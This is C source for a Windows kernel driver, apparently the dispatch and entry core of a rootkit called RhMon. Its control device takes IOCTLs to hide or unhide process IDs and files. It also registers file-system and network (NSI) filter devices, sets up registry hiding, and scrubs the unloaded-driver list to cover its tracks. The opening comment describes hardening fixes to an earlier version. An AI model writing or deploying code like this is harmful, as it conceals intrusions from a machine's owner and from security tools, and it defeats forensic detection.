#include "RhMon.h"

/* Fixes vs. the original sketch: input buffers are length-checked before
   dereference, the catch-all dispatch completes unknown devices instead of
   forwarding to a possibly-NULL lower device, and a failed hide/fs/nsi/reg
   init no longer leaves the driver half-registered (Unload tolerates it). */

PDRIVER_OBJECT g_DriverObj = NULL;
ULONG RhmonServiceIndex = MAXULONG;
static PDEVICE_OBJECT g_Control = NULL;
static BOOLEAN g_Fs, g_Nsi, g_Hide, g_Reg;

static NTSTATUS RhmonControl(PDEVICE_OBJECT dev, PIRP irp)
{
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(irp);
    NTSTATUS st = STATUS_INVALID_DEVICE_REQUEST;
    ULONG outLen = 0;
    PVOID buf = irp->AssociatedIrp.SystemBuffer;
    UNREFERENCED_PARAMETER(dev);

    if (sp->MajorFunction == IRP_MJ_CREATE ||
        sp->MajorFunction == IRP_MJ_CLOSE ||
        sp->MajorFunction == IRP_MJ_CLEANUP) {
        irp->IoStatus.Status = STATUS_SUCCESS;
        IoCompleteRequest(irp, IO_NO_INCREMENT);
        return STATUS_SUCCESS;
    }
    if (sp->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        ULONG inLen = sp->Parameters.DeviceIoControl.InputBufferLength;
        switch (sp->Parameters.DeviceIoControl.IoControlCode) {
        case IOCTL_RHMON_ENABLE:   st = STATUS_SUCCESS; break;
        case IOCTL_RHMON_ADD_PID:
            st = (inLen >= sizeof(ULONG) && buf) ? RhmonHidePid(*(PULONG)buf) : STATUS_BUFFER_TOO_SMALL;
            break;
        case IOCTL_RHMON_DEL_PID:
            st = (inLen >= sizeof(ULONG) && buf) ? RhmonUnhidePid(*(PULONG)buf) : STATUS_BUFFER_TOO_SMALL;
            break;
        case IOCTL_RHMON_ADD_FILE:
            st = (inLen >= sizeof(RHMON_NAME) && buf) ? RhmonAddFile((PRHMON_NAME)buf) : STATUS_BUFFER_TOO_SMALL;
            break;
        case IOCTL_RHMON_DEL_FILE:
            st = (inLen >= sizeof(RHMON_NAME) && buf) ? RhmonDelFile((PRHMON_NAME)buf) : STATUS_BUFFER_TOO_SMALL;
            break;
        case IOCTL_RHMON_STATE:
            if (sp->Parameters.DeviceIoControl.OutputBufferLength < sizeof(RHMON_STATE) || !buf) { st = STATUS_BUFFER_TOO_SMALL; break; }
            RhmonGetState((PRHMON_STATE)buf);
            outLen = sizeof(RHMON_STATE);
            st = STATUS_SUCCESS;
            break;
        }
    }
    irp->IoStatus.Status = st;
    irp->IoStatus.Information = outLen;
    IoCompleteRequest(irp, IO_NO_INCREMENT);
    return st;
}

static NTSTATUS RhmonDispatch(PDEVICE_OBJECT dev, PIRP irp)
{
    if (dev == g_Control)  return RhmonControl(dev, irp);
    if (g_FsFilter && dev == g_FsFilter)  return RhmonFsDispatch(dev, irp);
    if (g_NsiFilter && dev == g_NsiFilter) return RhmonNsiDispatch(dev, irp);
    irp->IoStatus.Status = STATUS_INVALID_DEVICE_REQUEST;
    IoCompleteRequest(irp, IO_NO_INCREMENT);
    return STATUS_INVALID_DEVICE_REQUEST;
}

static VOID RhmonUnload(PDRIVER_OBJECT drv)
{
    UNICODE_STRING dos = RTL_CONSTANT_STRING(RHMON_DOS_NAME);
    UNREFERENCED_PARAMETER(drv);
    if (g_Reg)  { RhmonTeardownReg();  g_Reg = FALSE; }
    if (g_Hide) { RhmonTeardownHide(); g_Hide = FALSE; }
    if (g_Nsi)  { RhmonTeardownNsi();  g_Nsi = FALSE; }
    if (g_Fs)   { RhmonTeardownFs();   g_Fs = FALSE; }
    if (g_Control) { IoDeleteSymbolicLink(&dos); IoDeleteDevice(g_Control); g_Control = NULL; }
}

NTSTATUS DriverEntry(PDRIVER_OBJECT drv, PUNICODE_STRING reg)
{
    UNICODE_STRING dev = RTL_CONSTANT_STRING(RHMON_DEVICE_NAME);
    UNICODE_STRING dos = RTL_CONSTANT_STRING(RHMON_DOS_NAME);
    NTSTATUS st;
    UNREFERENCED_PARAMETER(reg);

    g_DriverObj = drv;
    drv->DriverUnload = RhmonUnload;
    for (ULONG i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++) drv->MajorFunction[i] = RhmonDispatch;

    st = IoCreateDevice(drv, 0, &dev, FILE_DEVICE_UNKNOWN, FILE_DEVICE_SECURE_OPEN, FALSE, &g_Control);
    if (!NT_SUCCESS(st)) return st;
    st = IoCreateSymbolicLink(&dos, &dev);
    if (!NT_SUCCESS(st)) { IoDeleteDevice(g_Control); g_Control = NULL; return st; }

    if (NT_SUCCESS(RhmonInitHide())) { g_Hide = TRUE; RhmonScrubUnloaded(); }
    if (NT_SUCCESS(RhmonInitFs()))  g_Fs = TRUE;
    if (NT_SUCCESS(RhmonInitNsi())) g_Nsi = TRUE;
    if (NT_SUCCESS(RhmonInitReg())) g_Reg = TRUE;
    ClearFlag(g_Control->Flags, DO_DEVICE_INITIALIZING);
    return STATUS_SUCCESS;
}
